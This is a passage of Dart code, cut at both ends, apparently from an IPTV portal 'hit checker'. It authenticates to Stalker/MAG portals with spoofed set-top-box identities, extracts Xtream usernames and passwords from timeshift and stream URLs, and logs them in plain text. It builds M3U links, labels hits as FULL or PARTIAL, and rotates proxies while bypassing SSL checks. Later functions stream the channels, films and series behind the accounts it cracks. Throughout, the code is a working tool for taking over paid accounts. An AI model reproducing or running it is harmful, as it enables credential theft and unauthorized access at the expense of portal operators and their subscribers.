                  final v = (map[pk] ?? '').toString().trim();
                  if (v.isNotEmpty && v != 'null' && v != '0') { passVal = v; break; }
                }
              }
            }
          }
        } catch (_) {}
      }

      // ── Méthode tv_archive : extrait les credentials depuis l'URL de timeshift ─
      // La commande tv_archive/get_link_for_channel renvoie une URL de la forme
      // /timeshifts/USER/PASS/... ou /timeshift/USER/PASS/... — les creds Xtream
      // y sont toujours présents même quand get_profile / get_main_info ne les expose pas.
      if ((userVal == null || passVal == null) && idChaine != null) {
        try {
          final iphoneHeaders = Map<String, String>.from(stbHeaders)
            ..['User-Agent'] = _iphoneUa;
          // Essaie le ch_id réel, puis les IDs 1-6 (séquentiels sur beaucoup de portails)
          final candidateIds = [idChaine, ...List.generate(6, (i) => '${i + 1}')];
          for (final cid in candidateIds) {
            final tvUrl = '$hostEndpoint?type=tv_archive&action=get_link_for_channel'
                '&ch_id=$cid&token=$token&JsHttpRequest=1-xml';
            final (tvBody, tvSt) = await _getWithCurl(tvUrl, iphoneHeaders, proxy: proxy)
                .timeout(const Duration(seconds: 5), onTimeout: () => (null, null));
            if (tvSt != 200 || tvBody == null) continue;
            try {
              final cmd = ((jsonDecode(tvBody) as Map?)?['js'] as Map?)?['cmd']?.toString() ?? '';
              final m = RegExp(r'/timeshift[s]?/([^/]+)/([^/]+)/').firstMatch(cmd);
              if (m != null) {
                userVal ??= m.group(1);
                passVal ??= m.group(2);
                print('[SHAMMA] tv_archive creds: user=$userVal pass=$passVal');
                break;
              }
            } catch (_) {}
          }
        } catch (_) {}
      }

      String realUrl = '';
      if (fluxUrl.isNotEmpty) {
        try {
          final fu = Uri.parse(fluxUrl);
          if (fu.scheme.isNotEmpty && fu.host.isNotEmpty) {
            realUrl = fu.hasPort ? '${fu.scheme}://${fu.host}:${fu.port}' : '${fu.scheme}://${fu.host}';
          }
        } catch (_) {}
      }

      // Dernier recours : extraire user/pass depuis le chemin du flux Xtream.
      // Les panels Xtream-compatibles (panel-infinity, etc.) génèrent des URLs
      // de la forme  /live/user/pass/id.ts  ou  /user/pass/id.ts.
      // C'est fiable car le serveur y met les vrais credentials Xtream.
      if ((userVal == null || passVal == null) && fluxUrl.isNotEmpty) {
        try {
          final fu = Uri.parse(fluxUrl);
          final segs = fu.pathSegments.where((s) => s.isNotEmpty).toList();
          // /live/user/pass/id  ou  /movie/user/pass/id  ou  /series/user/pass/…
          if (segs.length >= 3 && ['live', 'movie', 'series', 'timeshift'].contains(segs[0])) {
            final u = segs[1]; final p = segs[2];
            if (!RegExp(r'^\d+$').hasMatch(u) && u != 'null') userVal ??= u;
            if (!RegExp(r'^\d+$').hasMatch(p) && p != 'null') passVal ??= p;
          }
          // /user/pass/id  (3 segments, dernier = id numérique ou fichier .ts/.m3u8)
          else if (segs.length >= 3) {
            final last = segs.last;
            final isIdOrFile = RegExp(r'^\d+(\.\w+)?$').hasMatch(last);
            if (isIdOrFile) {
              final u = segs[segs.length - 3]; final p = segs[segs.length - 2];
              if (!RegExp(r'^\d+$').hasMatch(u) && u != 'null') userVal ??= u;
              if (!RegExp(r'^\d+$').hasMatch(p) && p != 'null') passVal ??= p;
            }
          }
          // Nettoie les extensions résiduelles
          if (userVal != null && userVal.contains('.')) userVal = userVal.split('.').first;
          if (passVal != null && passVal.contains('.')) passVal = passVal.split('.').first;
          print('[SHAMMA] creds depuis flux: user=$userVal pass=$passVal url=$fluxUrl');
        } catch (_) {}
      }

      String m3uVal = 'No M3U';
      if (userVal != null && passVal != null) {
        final base = realUrl.isNotEmpty ? realUrl : portalBase;
        m3uVal = '$base/get.php?username=$userVal&password=$passVal&type=m3u';
      }

      // En mode proxy, chaque requête arrive d'une IP différente :
      // le TLD fallback suffit (ip-api.com ne donnerait que l'IP du proxy).
      final country = proxy != null ? _countryFromTld(portalBase) : await getCountryFromServer(portalBase);

      // Détection version portail depuis /c/version.js (façon Red_Bleu)
      String portalVersion = '';
      try {
        final vDio = _getDio(proxy);
        vDio.options.connectTimeout = const Duration(seconds: 3);
        vDio.options.receiveTimeout = const Duration(seconds: 3);
        final vr = await vDio.get('$portalBase/c/version.js');
        if (vr.statusCode == 200) {
          final vb = vr.data.toString();
          final m1 = RegExp(r'"version"\s*:\s*"([^"]+)"').firstMatch(vb);
          portalVersion = m1?.group(1) ?? '';
          if (portalVersion.isEmpty) {
            // Fallback : version = "5.0.0" ou version = '5.0.0' → capture chiffres/points
            final m2 = RegExp(r'version\s*=\s*["\x27]([0-9][0-9._\-a-zA-Z]{0,28})["\x27]').firstMatch(vb);
            portalVersion = m2?.group(1) ?? '';
          }
        }
      } catch (_) {}

      // Détection nom/marque du panneau via get_panel_info
      String panelName = '';
      try {
        final piUrl = '$hostEndpoint?type=stb&action=get_panel_info&JsHttpRequest=1-xml';
        final (piBody, piSt) = await _getWithCurl(piUrl, stbHeaders, proxy: proxy)
            .timeout(const Duration(seconds: 4), onTimeout: () => (null, null));
        if (piSt == 200 && piBody != null && piBody.isNotEmpty) {
          try {
            final piData = jsonDecode(piBody);
            final piJs = piData is Map ? (piData['js'] ?? piData) : null;
            if (piJs is Map) {
              for (final k in ['name', 'panel_name', 'title', 'description']) {
                final v = piJs[k]?.toString().trim() ?? '';
                if (v.isNotEmpty && v != 'null') { panelName = v; break; }
              }
            }
          } catch (_) {}
        }
      } catch (_) {}

      // URL propre pour boîtier MAG (ex: /c/ au lieu de /c/portal.php)
      final portalUrl = _derivePortalUrl(hostEndpoint);

      // ── Collecte des tests de flux ────────────────────────────────────
      // Les tests sont exécutés dès qu'on a un token valide (hit MAG). Si on a
      // aussi des creds user/pass extraits (dual Xtream), on teste aussi
      // player_api et m3u_plus. Un hit MAG pur doit TOUJOURS montrer au moins
      // le test MAC + un test de flux live direct.
      final streamTests = <String, dynamic>{};
      // Test MAC (handshake réussi → le token est obtenu)
      streamTests['mac'] = 'Handshake OK ($successMethod)';
      // Test du flux live direct via create_link (déjà calculé plus haut)
      if (fluxUrl.isNotEmpty) {
        try {
          final (_, liveCode) = await _getWithCurlExe(fluxUrl, stbHeaders, baseTimeout: 6, proxy: proxy);
          if (liveCode == 200 || liveCode == 302 || liveCode == 206) {
            streamTests['ts'] = 'Flux actif ($liveCode)';
          } else {
            streamTests['ts'] = 'Inactif ($liveCode)';
          }
        } catch (_) {
          streamTests['ts'] = 'Inactif (timeout)';
        }
      } else {
        streamTests['ts'] = 'Non testable (pas d\'URL flux)';
      }
      // Tests Xtream complémentaires si on a extrait user/pass.
      // ⚠ Un portail MAG/Stalker pur n'a pas d'endpoint Xtream : player_api.php
      // et get.php renvoient 404/410. Ce n'est PAS un échec du compte (les creds
      // STB restent valides via MAC) → on l'affiche comme « N/A » et non « Failed ».
      bool xtreamSupported = false;
      if (userVal != null && passVal != null) {
        final playerApiUrl = '$hostEndpoint/player_api.php?username=$userVal&password=$passVal';
        final (_, playerApiCode) = await _getWithCurlExe(playerApiUrl, stbHeaders, baseTimeout: 5, proxy: proxy);
        if (playerApiCode == 200) {
          streamTests['player_api'] = 'API OK (Active)';
          xtreamSupported = true;
        } else if (playerApiCode == 404 || playerApiCode == 410) {
          streamTests['player_api'] = 'N/A — portail MAG (pas d\'API Xtream)';
        } else {
          streamTests['player_api'] = 'Failed ($playerApiCode)';
        }
        final m3uUrl = '$hostEndpoint/get.php?username=$userVal&password=$passVal&type=m3u_plus';
        final (_, m3uCode) = await _getWithCurlExe(m3uUrl, stbHeaders, baseTimeout: 5, proxy: proxy);
        if (m3uCode == 200) {
          streamTests['m3u'] = 'M3U généré (m3u_plus)';
          xtreamSupported = true;
        } else if (m3uCode == 404 || m3uCode == 410) {
          streamTests['m3u'] = 'N/A — portail MAG (pas de lien M3U)';
        } else {
          streamTests['m3u'] = 'Failed ($m3uCode)';
        }
      }
      // Test Enigma2.php (indépendant des creds)
      try {
        final enigmaUrl = '$hostEndpoint/enigma2.php';
        final (_, enigmaCode) = await _getWithCurlExe(enigmaUrl, stbHeaders, baseTimeout: 5, proxy: proxy);
        if (enigmaCode == 200 || enigmaCode == 302) {
          streamTests['enigma2'] = 'Présent ($enigmaCode)';
        }
      } catch (_) {}

      return {
        'valid': true, 'type': 'mag', 'mac': macDecode, 'host': hostEndpoint,
        'portal_url': portalUrl,
        'hit_type': _noContent ? 'HIT_AUTH' : (liveCount > 0 && vodCount > 0 && seriesCount > 0 ? 'FULL' : 'PARTIAL'),
        'profile_variant': successProfileVariant,
        'exp': expires, 'live': liveCount, 'vod': vodCount, 'series': seriesCount,
        'live_cats': liveCats, 'vod_cats': vodCats, 'series_cats': seriesCats,
        'device_ids': ids, 'responseCode': '200', 'method_used': successMethod,
        'model_used': successModel, 'flux_status': fluxStatus, 'flux_url': fluxUrl,
        'user': userVal, 'pass': passVal, 'm3u': m3uVal,
        'country': country, 'portal_version': portalVersion, 'panel_name': panelName, 'token': token,
        'max_conn': _maxConn, 'active_conn': _activeConn, 'is_trial': _isTrial,
        'plan_name': _planName, 'created_at': _createdAt, 'latency_ms': latencyMs,
        'live_total': liveTotalItems, 'vod_total': vodTotalItems, 'series_total': seriesTotalItems,
        'proxy_used': proxy?['http'] ?? '',
        'stream_tests': streamTests,
        'xtream_supported': xtreamSupported,
      };
    } catch (e) {
      return {'valid': false, 'reason': 'Erreur', 'responseCode': 'ERROR'};
    }
  }

  /// Appelle _getWithCurl plusieurs fois jusqu'a obtenir un corps non vide
  /// (le portail peut throttler ponctuellement l'IP directe du telephone).
  Future<String?> _curlRetry(String url, Map<String, String> headers, {int tries = 3}) async {
    for (var i = 0; i < tries; i++) {
      try {
        final (body, st) = await _getWithCurl(url, headers, proxy: null);
        if (st == 200 && body != null && body.trim().isNotEmpty) return body;
      } catch (_) {}
      await Future.delayed(const Duration(milliseconds: 400));
    }
    return null;
  }

  /// Teste la LECTURE reelle d'un flux pour une MAG, EN DIRECT (sans proxy).
  /// Regenere un lien de flux et verifie qu'on recoit vraiment de la video.
  /// Retourne { ok, streamUrl, contentType, node, channel, bytes, reason }.
  /// Le direct est force car les noeuds video bloquent les IP datacenter/proxy.
  Future<Map<String, dynamic>> testMagStream(String server, String mac) async {
    final macDecode = Uri.decodeComponent(mac).toUpperCase().replaceAll('-', ':');
    if (!_isValidStalkerMac(macDecode)) {
      return {'ok': false, 'reason': 'MAC invalide'};
    }
    final ids = _generateIds(macDecode);
    final portal = _normalizeMagPortal(server);
    final serv = portal['serv']!;
    final endpoints = _magEndpointCandidates(server);
    const ua = 'Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 '
        '(KHTML, like Gecko) MAG250 stbapp ver: 4 rev: 1612 Mobile Safari/533.3';

    // 1) Handshake DIRECT (proxy: null) -> token + bon endpoint
    String? token;
    String host = endpoints.first;
    for (final ep in endpoints) {
      final hsUrl = '$ep?type=stb&action=handshake&token=&prehash=0&JsHttpRequest=1-xml';
      final (body, st) = await _getWithCurl(
          hsUrl, _getMagHeaders(ep, serv, ua, macDecode, ids['adid']!, ''),
          proxy: null);
      if (st == 404) continue;
      if (st == 200 && body != null) {
        final tk = _extractTokenFromBody(body);
        if (tk != null) { token = tk; host = ep; break; }
      }
    }
    if (token == null || token.isEmpty) {
      return {'ok': false, 'reason': 'Pas de token en direct (ton IP est peut-etre bloquee pour le handshake).'};
    }
    final headers = _getMagHeaders(host, serv, ua, macDecode, ids['adid']!, token);

    // 1b) get_profile — portails stricts refusent type=itv sans cette étape
    try {
      final sn = ids['sn_cut']!;
      final devId = ids['device1']!;
      final sig = ids['signature']!;
      final ts = (DateTime.now().millisecondsSinceEpoch ~/ 1000).toString();
      final profileUrl = '$host?type=stb&action=get_profile&hd=1&num_banks=2&sn=$sn&stb_type=MAG250&image_version=218&auth_second_step=1&hw_version=1.7-BD-00&not_valid_token=0&hw_version_2=$devId&timestamp=$ts&api_signature=262&prehash=$sig&JsHttpRequest=1-xml';
      await _getWithCurl(profileUrl, headers, proxy: null)
          .timeout(const Duration(seconds: 5), onTimeout: () => (null, null));
      // Variante minimale en cas d'échec de la principale
      final fallUrl = '$host?type=stb&action=get_profile&sn=$sn&JsHttpRequest=1-xml';
      await _getWithCurl(fallUrl, headers, proxy: null)
          .timeout(const Duration(seconds: 3), onTimeout: () => (null, null));
    } catch (_) {}

    // 2) Genres -> premier genre (avec ré-essais)
    String genreId = '';
    final g = await _curlRetry('$host?type=itv&action=get_genres&JsHttpRequest=1-xml', headers);
    if (g != null) {
      try {
        final list = _parseGenreList(jsonDecode(g))
            .where((x) => x is Map && x['id'].toString() != '*' && x['id'].toString().isNotEmpty)
            .toList();
        if (list.isNotEmpty) genreId = list.first['id'].toString();
      } catch (_) {}
    }

    // 3) Liste des chaines -> commande (cmd) + nom. On essaie get_ordered_list
    //    (avec le genre, puis sans), puis get_all_channels en dernier recours.
    String? realCmd;
    String? chName;

    void pickFrom(String? body) {
      if (realCmd != null || body == null) return;
      try {
        final d = jsonDecode(body);
        final js = d is Map ? d['js'] : null;
        final data = js is Map ? js['data'] : (js is List ? js : null);
        if (data is List && data.isNotEmpty) {
          for (final c in data) {
            final cmd = (c is Map ? c['cmd']?.toString() : null) ?? '';
            if (cmd.isNotEmpty) {
              realCmd = cmd;
              chName = c['name']?.toString();
              break;
            }
          }
        }
      } catch (_) {}
    }

    pickFrom(await _curlRetry('$host?type=itv&action=get_ordered_list&genre=$genreId&force_ch_link_check=&fav=0&sortby=number&hd=0&p=1&JsHttpRequest=1-xml', headers));
    if (realCmd == null) {
      pickFrom(await _curlRetry('$host?type=itv&action=get_ordered_list&genre=*&p=1&JsHttpRequest=1-xml', headers));
    }
    if (realCmd == null) {
      pickFrom(await _curlRetry('$host?type=itv&action=get_all_channels&JsHttpRequest=1-xml', headers));
    }
    if (realCmd == null || realCmd!.isEmpty) {
      return {'ok': false, 'reason': 'Aucune chaine recuperee (ton IP est peut-etre throttlee, reessaie).'};
    }

    // 4) create_link -> URL de flux reelle
    String streamUrl = '';
    final cmdEnc = Uri.encodeComponent(realCmd!);
    final lk = await _curlRetry('$host?type=itv&action=create_link&cmd=$cmdEnc&JsHttpRequest=1-xml', headers);
    if (lk != null) {
      try {
        final lkData = jsonDecode(lk);
        final js = lkData is Map ? lkData['js'] : null;
        final cmd = js is Map ? (js['cmd']?.toString() ?? '') : '';
        streamUrl = _parseMagCmd(cmd);
      } catch (_) {}
    }
    if (streamUrl.isEmpty || !streamUrl.startsWith('http')) {
      final direct = _parseMagCmd(realCmd!);
      if (direct.startsWith('http')) streamUrl = direct;
    }
    if (streamUrl.isEmpty) {
      return {'ok': false, 'reason': 'Lien de flux non genere'};
    }

    // 5) Verifie que la video arrive VRAIMENT (direct, suit les redirections).
    //    On tente l'URL telle quelle, puis un repli http:80 si elle est en
    //    https:443 (le flux reel de ces portails est souvent servi en http:80).
    final candidates = <String>[streamUrl];
    try {
      final u = Uri.parse(streamUrl);
      if (u.scheme == 'https') {
        candidates.add(u.replace(scheme: 'http', port: 80).toString());
      }
    } catch (_) {}

    // En-tetes que la box/TV MAG envoie au noeud video : sans eux, beaucoup
    // de noeuds repondent une page d'erreur HTML au lieu de la video.
    final streamHeaders = {
      'User-Agent': ua,
      'Referer': serv,
      'Accept': '*/*',
      'Cookie': 'mac=$macDecode; stb_lang=en; timezone=${_randomTz()}',
      'Authorization': 'Bearer $token',
    };

    Map<String, dynamic>? lastErr;
    for (final url in candidates) {
      try {
        final dio = _getDio(null); // utilise _getDio pour le bypass SSL auto-signé
        dio.options = dio.options.copyWith(
          followRedirects: true,
          maxRedirects: 5,
          responseType: ResponseType.stream,
          validateStatus: (s) => s != null && s < 400,
          connectTimeout: const Duration(seconds: 8),
          receiveTimeout: const Duration(seconds: 10),
          headers: streamHeaders,
        );
        final resp = await dio.get(url);
        final ct = (resp.headers.value('content-type') ?? '').toLowerCase();
        final node = resp.realUri.host;

        int got = 0;
        final body = resp.data as ResponseBody;
        await for (final chunk in body.stream) {
          got += chunk.length;
          if (got > 8192) break;
        }

        // Un vrai flux = n'importe quels octets d'un noeud qui ne renvoie PAS
        // une page d'erreur HTML/JSON. Le mini lecteur reste le juge final.
        final isErrorPage = ct.contains('text/html') || ct.contains('application/json');
        final looksVideo = !isErrorPage && (got > 0 ||
            ct.contains('video') || ct.contains('mp2t') ||
            ct.contains('octet-stream') || ct.contains('mpegurl') ||
            ct.contains('mpeg'));
        if (looksVideo) {
          return {
            'ok': true,
            'streamUrl': url,
            'contentType': ct.isEmpty ? 'video/mp2t' : ct,
            'node': node,
            'channel': chName,
            'bytes': got,
          };
        }
        lastErr = {
          'ok': false,
          'reason': isErrorPage
              ? 'Le noeud video renvoie une page d\'erreur (compte peut-etre sature/limite).'
              : 'Le serveur video repond mais 0 octet. Lance quand meme le mini lecteur, il gere mieux les flux TS/HLS.',
          'streamUrl': url,
          'node': node,
        };
      } catch (e) {
        lastErr = {'ok': false, 'reason': 'Flux injoignable en direct : $e', 'streamUrl': url};
      }
    }
    return lastErr ?? {'ok': false, 'reason': 'Flux injoignable', 'streamUrl': streamUrl};
  }

  static const String _magUa =
      'Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 '
      '(KHTML, like Gecko) MAG250 stbapp ver: 4 rev: 1612 Mobile Safari/533.3';

  /// Recupere la LISTE des chaines live d'un portail MAG (pour zapper dans le
  /// mini lecteur). Retourne {ok, host, serv, token, mac, channels:[{name,cmd}]}.
  Future<Map<String, dynamic>> getMagChannelList(String server, String mac) async {
    final macDecode = Uri.decodeComponent(mac).toUpperCase().replaceAll('-', ':');
    if (!_isValidStalkerMac(macDecode)) {
      return {'ok': false, 'reason': 'MAC invalide'};
    }
    final ids = _generateIds(macDecode);
    final portal = _normalizeMagPortal(server);
    final serv = portal['serv']!;
    final endpoints = _magEndpointCandidates(server);
    String? token;
    String host = endpoints.first;
    for (final ep in endpoints) {
      final hsUrl = '$ep?type=stb&action=handshake&token=&prehash=0&JsHttpRequest=1-xml';
      final (body, st) = await _getWithCurl(
          hsUrl, _getMagHeaders(ep, serv, _magUa, macDecode, ids['adid']!, ''),
          proxy: null);
      if (st == 404) continue;
      if (st == 200 && body != null) {
        final tk = _extractTokenFromBody(body);
        if (tk != null) { token = tk; host = ep; break; }
      }
    }
    if (token == null || token.isEmpty) {
      return {'ok': false, 'reason': 'Pas de token en direct (IP peut-etre bloquee).'};
    }
    final headers = _getMagHeaders(host, serv, _magUa, macDecode, ids['adid']!, token);

    // 1) Table des genres/categories : id -> titre (dans l'ordre du portail).
    final genreTitle = <String, String>{};
    final genreOrder = <String>[]; // titres dans l'ordre
    final genreIds = <String>[];   // ids (hors "*")
    final gBody = await _curlRetry('$host?type=itv&action=get_genres&JsHttpRequest=1-xml', headers);
    if (gBody != null) {
      try {
        for (final x in _parseGenreList(jsonDecode(gBody))) {
          if (x is! Map) continue;
          final gid = x['id']?.toString() ?? '';
          final title = (x['title']?.toString() ?? '').trim();
          if (gid.isEmpty || gid == '*') continue;
          genreTitle[gid] = title.isEmpty ? 'Categorie $gid' : title;
          genreOrder.add(genreTitle[gid]!);
          genreIds.add(gid);
        }
      } catch (_) {}
    }

    final channels = <Map<String, String>>[];
    // Base URL pour les logos (scheme + host + port)
    final _logoBase = () {
      final u = Uri.tryParse(host);
      if (u == null) return '';
      return '${u.scheme}://${u.host}${u.hasPort ? ":${u.port}" : ""}';
    }();

    void collect(String? body) {
      if (body == null) return;
      try {
        final d = jsonDecode(body);
        final js = d is Map ? d['js'] : null;
        final data = js is Map ? js['data'] : (js is List ? js : null);
        if (data is List) {
          for (final c in data) {
            if (c is! Map) continue;
            final cmd = c['cmd']?.toString() ?? '';
            final name = c['name']?.toString() ?? '';
            if (cmd.isEmpty) continue;
            final gid = c['tv_genre_id']?.toString() ?? '';
            final cat = genreTitle[gid] ?? 'Autres';
            // Logo : chemin relatif → URL absolue
            final logoPath = c['logo']?.toString() ?? '';
            String logoUrl = '';
            if (logoPath.isNotEmpty && _logoBase.isNotEmpty) {
              logoUrl = logoPath.startsWith('http') ? logoPath
                  : logoPath.startsWith('/') ? '$_logoBase$logoPath'
                  : '$_logoBase/stalker_portal/misc/logos/320/$logoPath';
            }
            channels.add({
              'name': name.isEmpty ? 'Chaine' : name,
              'cmd': cmd,
              'category': cat,
              'type': 'itv',
              'id': c['id']?.toString() ?? '',
              'logo': logoUrl,
            });
          }
        }
      } catch (_) {}
    }

    // get_all_channels d'abord (liste complete avec tv_genre_id).
    collect(await _curlRetry('$host?type=itv&action=get_all_channels&JsHttpRequest=1-xml', headers));
    // Repli : parcourir les genres un par un (la categorie est alors connue).
    if (channels.isEmpty) {
      for (final gid in genreIds.take(12)) {
        final before = channels.length;
        collect(await _curlRetry('$host?type=itv&action=get_ordered_list&genre=$gid&force_ch_link_check=&fav=0&sortby=number&hd=0&p=1&JsHttpRequest=1-xml', headers));
        // Les chaines de ce genre n'ont pas tv_genre_id : on force la categorie.
        for (int i = before; i < channels.length; i++) {
          if (channels[i]['category'] == 'Autres') {
            channels[i]['category'] = genreTitle[gid] ?? 'Autres';
          }
        }
        if (channels.length > 600) break;
      }
    }
    if (channels.isEmpty) {
      return {'ok': false, 'reason': 'Aucune chaine recuperee (IP peut-etre throttlee, reessaie).'};
    }

    // Liste ordonnee des categories reellement presentes.
    final present = <String>{for (final c in channels) c['category'] ?? 'Autres'};
    final categories = <String>[
      for (final t in genreOrder) if (present.contains(t)) t,
      if (present.contains('Autres')) 'Autres',
    ];

    return {
      'ok': true,
      'host': host,
      'serv': serv,
      'token': token,
      'mac': macDecode,
      'channels': channels,
      'categories': categories,
    };
  }

  /// Recupere les categories + items d'un type de contenu (vod=films,
  /// series=series) en REUTILISANT la session (token) deja obtenue pour le
  /// live -> pas de nouveau handshake, donc pas de coupure de session.
  /// Retourne {ok, channels:[{name,cmd,category,type}], categories:[...]}.
  Future<Map<String, dynamic>> getMagCategoryList({
    required String host,
    required String serv,
    required String mac,
    required String token,
    required String type, // 'vod' ou 'series'
  }) async {
    final ids = _generateIds(mac);
    final headers = _getMagHeaders(host, serv, _magUa, mac, ids['adid']!, token);

    final catTitle = <String, String>{};
    final catOrder = <String>[];
    final catIds = <String>[];
    final cBody = await _curlRetry('$host?type=$type&action=get_categories&JsHttpRequest=1-xml', headers);
    if (cBody != null) {
      try {
        final js = (jsonDecode(cBody) is Map) ? jsonDecode(cBody)['js'] : null;
        if (js is List) {
          for (final x in js) {
            if (x is! Map) continue;
            final id = x['id']?.toString() ?? '';
            final title = (x['title']?.toString() ?? '').trim();
            if (id.isEmpty || id == '*') continue;
            catTitle[id] = title.isEmpty ? 'Categorie $id' : title;
            catOrder.add(catTitle[id]!);
            catIds.add(id);
          }
        }
      } catch (_) {}
    }
    if (catIds.isEmpty) {
      return {'ok': false, 'reason': 'Aucune categorie $type'};
    }

    final items = <Map<String, String>>[];
    for (final cid in catIds) {
      final body = await _curlRetry('$host?type=$type&action=get_ordered_list&category=$cid&sortby=added&p=1&JsHttpRequest=1-xml', headers);
      if (body == null) continue;
      try {
        final d = jsonDecode(body);
        final js = d is Map ? d['js'] : null;
        final data = js is Map ? js['data'] : (js is List ? js : null);
        if (data is List) {
          for (final c in data) {
            if (c is! Map) continue;
            final cmd = c['cmd']?.toString() ?? '';
            final name = c['name']?.toString() ?? '';
            final id = c['id']?.toString() ?? '';
            if (type == 'series') {
              // Une serie = un dossier d'episodes : on la garde (meme sans cmd)
              // avec son id pour pouvoir charger les episodes au clic.
              if (id.isEmpty && cmd.isEmpty) continue;
              items.add({
                'name': name.isEmpty ? 'Serie' : name,
                'cmd': cmd,
                'category': catTitle[cid] ?? 'Autres',
                'type': 'series',
                'seriesId': id,
                'catId': cid,
              });
            } else {
              if (cmd.isEmpty) continue;
              items.add({
                'name': name.isEmpty ? 'Titre' : name,
                'cmd': cmd,
                'category': catTitle[cid] ?? 'Autres',
                'type': type,
              });
            }
          }
        }
      } catch (_) {}
      if (items.length > 800) break;
    }
    if (items.isEmpty) {
      return {'ok': false, 'reason': 'Aucun contenu $type recupere'};
    }
    final present = <String>{for (final c in items) c['category'] ?? 'Autres'};
    final categories = <String>[for (final t in catOrder) if (present.contains(t)) t];
    return {'ok': true, 'channels': items, 'categories': categories};
  }

  /// Recupere les episodes d'une serie (type=series) en reutilisant la session.
  /// Retourne {ok, episodes:[{name, cmd, episode}]}.
  Future<Map<String, dynamic>> getMagSeriesEpisodes({
    required String host,
    required String serv,
    required String mac,
    required String token,
    required String seriesId,
    String catId = '',
  }) async {
    final ids = _generateIds(mac);
    final headers = _getMagHeaders(host, serv, _magUa, mac, ids['adid']!, token);
    final episodes = <Map<String, String>>[];
    // On parcourt quelques pages (saisons/episodes selon le portail).
    for (int page = 1; page <= 3; page++) {
      final body = await _curlRetry(
          '$host?type=series&action=get_ordered_list&movie_id=$seriesId&category=$catId&season_id=0&episode_id=0&p=$page&JsHttpRequest=1-xml',
          headers);
      if (body == null) break;
      int added = 0;
      try {
        final d = jsonDecode(body);
        final js = d is Map ? d['js'] : null;
        final data = js is Map ? js['data'] : (js is List ? js : null);
        if (data is List) {
          for (final c in data) {
            if (c is! Map) continue;
            final cmd = c['cmd']?.toString() ?? '';
            final name = c['name']?.toString() ?? '';
            final serie = c['series'];
            if (serie is List && serie.isNotEmpty) {
              // La chaine porte une liste de numeros d'episodes.
              for (final ep in serie) {
                episodes.add({
                  'name': '${name.isEmpty ? 'Episode' : name} - Ep $ep',
                  'cmd': cmd,
                  'episode': ep.toString(),
                  'type': 'series',
                });
                added++;
              }
            } else if (cmd.isNotEmpty) {
              episodes.add({'name': name.isEmpty ? 'Episode' : name, 'cmd': cmd, 'episode': '', 'type': 'series'});
              added++;
            }
          }
        }
      } catch (_) {}
      if (added == 0) break;
      if (episodes.length > 300) break;
    }
    return {'ok': episodes.isNotEmpty, 'episodes': episodes};
  }

  /// EPG court (programme actuel + suivant) pour une chaine Stalker.
  /// Retourne {now: {name, timeFrom, timeTo, progress}, next: {name, timeFrom}}.
  Future<Map<String, dynamic>> getMagEpg({
    required String host,
    required String serv,
    required String mac,
    required String token,
    required String chId,
    int count = 2,
  }) async {
    if (chId.isEmpty) return {};
    final ids = _generateIds(mac);
    final headers = _getMagHeaders(host, serv, _magUa, mac, ids['adid']!, token);
    final url = '$host?type=itv&action=get_short_epg&ch_id=$chId&count=$count&JsHttpRequest=1-xml';
    final body = await _curlRetry(url, headers);
    if (body == null) return {};
    try {
      final d = jsonDecode(body);
      final js = d is Map ? d['js'] : null;
      List? programs;
      if (js is Map) {
        // La cle est le ch_id, ou "data"
        for (final v in js.values) { if (v is List) { programs = v; break; } }
      } else if (js is List) {
        programs = js;
      }
      if (programs == null || programs.isEmpty) return {};
      Map<String, dynamic> parseProg(Map p) {
        final name = p['name']?.toString() ?? '';
        final ts = int.tryParse(p['time']?.toString() ?? '0') ?? 0;
        final te = int.tryParse(p['time_to']?.toString() ?? '0') ?? 0;
        final now = DateTime.now().millisecondsSinceEpoch ~/ 1000;
        final progress = (ts > 0 && te > ts)
            ? ((now - ts) / (te - ts)).clamp(0.0, 1.0)
            : 0.0;
        String fmt(int t) {
          if (t == 0) return '';
          final d = DateTime.fromMillisecondsSinceEpoch(t * 1000);
          return '${d.hour.toString().padLeft(2, '0')}:${d.minute.toString().padLeft(2, '0')}';
        }
        return {
          'name': name,
          'timeFrom': fmt(ts),
          'timeTo': fmt(te),
          'progress': progress,
          'descr': p['descr']?.toString() ?? '',
          'startTs': ts,
          'durationMin': te > ts ? (te - ts) ~/ 60 : 0,
        };
      }
      final parsedAll = programs
          .where((p) => p is Map)
          .map((p) => parseProg(p as Map))
          .toList();
      return {
        'now': parsedAll.isNotEmpty ? parsedAll[0] : null,
        'next': parsedAll.length > 1 ? parsedAll[1] : null,
        'all': parsedAll,
      };
    } catch (_) { return {}; }
  }

  /// Extrait l'URL réelle d'un cmd Stalker en supprimant le préfixe lecteur.
  /// Formats reconnus : "ffmpeg http://…", "auto http://…", "vlc http://…", etc.
  static String _parseMagCmd(String raw) =>
      raw.replaceFirst(RegExp(r'^(?:ffmpeg|auto|vlc|mpv|mplayer|avplayer)\s+', caseSensitive: false), '').trim();

  /// Genere l'URL de flux reelle d'un item choisi (create_link), avec le token
  /// de session deja obtenu. [type] = itv (live), vod (film) ou series.
  /// [episode] = numero d'episode (series uniquement).
  Future<String?> createMagStreamUrl({
    required String host,
    required String serv,
    required String mac,
    required String token,
    required String cmd,
    String type = 'itv',
    String episode = '',
  }) async {
    final ids = _generateIds(mac);
    final headers = _getMagHeaders(host, serv, _magUa, mac, ids['adid']!, token);
    final cmdEnc = Uri.encodeComponent(cmd);
    // Les portails Stalker exigent type=vod pour create_link sur les épisodes
    // (type=series renvoie une réponse vide). Le numéro d'épisode va en &series=N.
    final linkType = (type == 'series') ? 'vod' : type;
    final epParam = (type == 'series' && episode.isNotEmpty) ? '&series=$episode' : '';
    final lk = await _curlRetry('$host?type=$linkType&action=create_link&cmd=$cmdEnc$epParam&JsHttpRequest=1-xml', headers);
    String streamUrl = '';
    if (lk != null) {
      try {
        final js = (jsonDecode(lk) is Map) ? jsonDecode(lk)['js'] : null;
        final c = js is Map ? (js['cmd']?.toString() ?? '') : '';
        streamUrl = _parseMagCmd(c);
      } catch (_) {}
    }
    // localhost/127.0.0.1 = cmd brut non résolu (create_link a échoué silencieusement)
    bool _isRealUrl(String u) =>
        u.startsWith('http') && !u.contains('localhost') && !u.contains('127.0.0.1');

    if (!_isRealUrl(streamUrl)) {
      final direct = _parseMagCmd(cmd);
      if (_isRealUrl(direct)) streamUrl = direct;
    }

    // Token expiré (create_link silencieusement vide) → nouveau handshake + retry
    if (!_isRealUrl(streamUrl)) {
      try {
        String? freshToken;
        String freshHost = host;
        for (final ep in _magEndpointCandidates(serv)) {
